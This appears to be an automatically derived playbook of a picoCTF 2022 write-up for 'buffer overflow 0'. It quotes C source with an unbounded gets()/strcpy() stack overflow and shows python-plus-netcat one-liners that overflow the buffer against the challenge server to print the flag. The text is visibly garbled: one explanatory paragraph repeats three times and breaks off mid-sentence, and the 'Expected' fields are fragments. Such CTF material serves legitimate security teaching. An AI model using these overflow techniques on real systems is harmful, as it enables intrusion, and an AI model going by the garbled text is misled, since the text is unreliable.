# buffer overflow 0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6FE0852D7831CBB1`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2022/Binary_Exploitation/buffer_overflow_0.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/buffer_overflow_0.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/257

## Concept

Challenge link: https://learn.cylabacademy.org/library/257

## Objective

Reproduce the documented solution for buffer overflow 0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Study the source code
- Study the source code (command 2)
- Study the source code (command 3)

## Tools

netcat, python, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/257

**Expected:** Level: Medium
Points: 100
Tags: picoCTF 2022, Binary Exploitation, gets
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: ALEX FULTON / PALASH OSWAL

Description:

Smash the stack
Let's start off simple, can you overflow the correct buffer? 

The program is available here. You can view source here. And connect with it using:
nc saturn.picoctf.net 61481
 
Hints:
1. How can you trigger the flag to print?
2. If you try to do the math by hand, maybe try and add a few more characters. 
   Sometimes there are things you aren't expecting.
3. Run man gets and read the BUGS section. How many characters can the program really read?

### exploitation: Study the source code

The main function of the program look like this This is a classic buffer overflow. The program sets up a signal handler catching SIGSEGV error conditions. SigSegV means a signal for memory access violation, essentially trying to read or write from/to a memory area that your process does not have access to. This is also known as a segmentation fault. When this happens the code in the sigsegv_handler is executed and tries to fix the problem or at least graciously quit the program. Conveniently, in

```c
int main(int argc, char **argv){
  
  FILE *f = fopen("flag.txt","r");
  if (f == NULL) {
    printf("%s %s", "Please create 'flag.txt' in this directory with your",
                    "own debugging flag.\n");
    exit(0);
  }
  
  fgets(flag,FLAGSIZE_MAX,f);
  signal(SIGSEGV, sigsegv_handler); // Set up signal handler
  
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  printf("Input: ");
  fflush(stdout);
  char buf1[100];
  gets(buf1); 
  vuln(buf1);
  printf("The program will exit now\n");
  return 0;
}
```

**Expected:** return address of the function stored on the stack.

### exploitation: Study the source code (command 2)

The main function of the program look like this This is a classic buffer overflow. The program sets up a signal handler catching SIGSEGV error conditions. SigSegV means a signal for memory access violation, essentially trying to read or write from/to a memory area that your process does not have access to. This is also known as a segmentation fault. When this happens the code in the sigsegv_handler is executed and tries to fix the problem or at least graciously quit the program. Conveniently, in

```c
void sigsegv_handler(int sig) {
  printf("%s\n", flag);
  fflush(stdout);
  exit(1);
}
```

**Expected:** return address of the function stored on the stack.

### exploitation: Study the source code (command 3)

The main function of the program look like this This is a classic buffer overflow. The program sets up a signal handler catching SIGSEGV error conditions. SigSegV means a signal for memory access violation, essentially trying to read or write from/to a memory area that your process does not have access to. This is also known as a segmentation fault. When this happens the code in the sigsegv_handler is executed and tries to fix the problem or at least graciously quit the program. Conveniently, in

```c
void vuln(char *input){
  char buf2[16];
  strcpy(buf2, input);
}
```

**Expected:** return address of the function stored on the stack.

### exploitation: Try exploitation locally

Let's try to overflow the buffer locally first. Ah, that's right. We need a dummy flag for testing. Success! We sent 20 bytes (slightly more than the buffer size of 16) and we got the flag.

```bash
┌──(kali㉿kali)-[/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_0]
└─$ chmod +x vuln

┌──(kali㉿kali)-[/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_0]
└─$ ./vuln
Please create 'flag.txt' in this directory with your own debugging flag.
```

### exploitation: Try exploitation locally (command 2)

Let's try to overflow the buffer locally first. Ah, that's right. We need a dummy flag for testing. Success! We sent 20 bytes (slightly more than the buffer size of 16) and we got the flag.

```bash
┌──(kali㉿kali)-[/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_0]
└─$ echo "<REDACTED_FLAG>" > flag.txt

┌──(kali㉿kali)-[/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_0]
└─$ python -c "print('A'*20)" | ./vuln
Input: <REDACTED_FLAG>
```

### flag_recovery: Connect to the server and get the flag

Finally, let's connect to the server and try to get the flag. If we don't succeed, we slightly increase the output until we do. For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_0]
└─$ python -c "print('A'*20)" | nc saturn.picoctf.net 61481

Input:
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_0]
└─$ python -c "print('A'*25)" | nc saturn.picoctf.net 61481
Input:

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Binary_Exploitation/Buffer_Overflow_0]
└─$ python -c "print('A'*30)" | nc saturn.picoctf.net 61481
Input: <REDACTED_FLAG>
```

**Expected:** output until we do.

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2022/Binary_Exploitation/buffer_overflow_0.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Binary_Exploitation/buffer_overflow_0.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
